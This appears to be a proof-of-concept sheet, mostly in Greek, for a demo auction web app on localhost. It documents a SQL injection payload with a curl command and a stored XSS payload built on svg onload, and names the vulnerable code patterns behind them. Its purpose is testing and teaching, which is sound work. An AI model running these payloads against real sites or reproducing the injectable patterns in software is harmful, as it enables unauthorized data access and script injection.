# PoCs — Branch_B (auctions): SQL Injection & Stored XSS

## #1 SQL Injection — `GET /auctions?q=`
- **Σημείο:** `app/modules/auctions/routes.py` (το `q` συνενώνεται στο SQL).
- **Payload:** `' OR 1=1 #`
- **Εκτέλεση:** `pocs/auctions/sqli.sh`
- **Αναμενόμενο (vulnerable):** εμφανίζεται το ιδιωτικό `PRIVATE_DEMO_01` που δεν
  φαίνεται στην κανονική λίστα → παράκαμψη του `is_public`.
- **Αναμενόμενο (secure):** το ιδιωτικό record παραμένει κρυφό.
- **Evidence:** [`evidence/sqli.log`](evidence/sqli.log), [`evidence/sqli.png`](evidence/sqli.png)
- **Reset:** δεν αλλάζει δεδομένα.

Χειροκίνητα:
```sh
curl -s -G http://127.0.0.1:5000/auctions --data-urlencode "q=' OR 1=1 #" | grep PRIVATE_DEMO_01
```

## #3 Stored XSS — `description` στο `/auctions/<id>`
- **Σημείο:** `app/modules/auctions/templates/auctions/detail.html` (`{{ auction.description|safe }}`).
- **Payload:**
  ```html
  <svg onload="document.body.insertAdjacentHTML('afterbegin','<h2 id=xss-proof>STORED_XSS_EXECUTED</h2>')"></svg>
  ```
- **Εκτέλεση:** `pocs/auctions/stored_xss.sh` (login ως `andreas`, αποθηκεύει το
  payload ως description της δημοπρασίας 101, ανοίγει το detail ως viewer).
- **Αναμενόμενο (vulnerable):** το `<svg onload>` σερβίρεται ως raw HTML και ο
  browser εκτελεί τον handler, εισάγοντας το marker `STORED_XSS_EXECUTED`.
- **Αναμενόμενο (secure):** η περιγραφή εμφανίζεται ως κείμενο (`&lt;svg…`).
- **Evidence:** [`evidence/stored_xss.log`](evidence/stored_xss.log), [`evidence/stored_xss.png`](evidence/stored_xss.png)
- **Reset:** MUTATING — το script επαναφέρει αυτόματα την αρχική περιγραφή της 101.
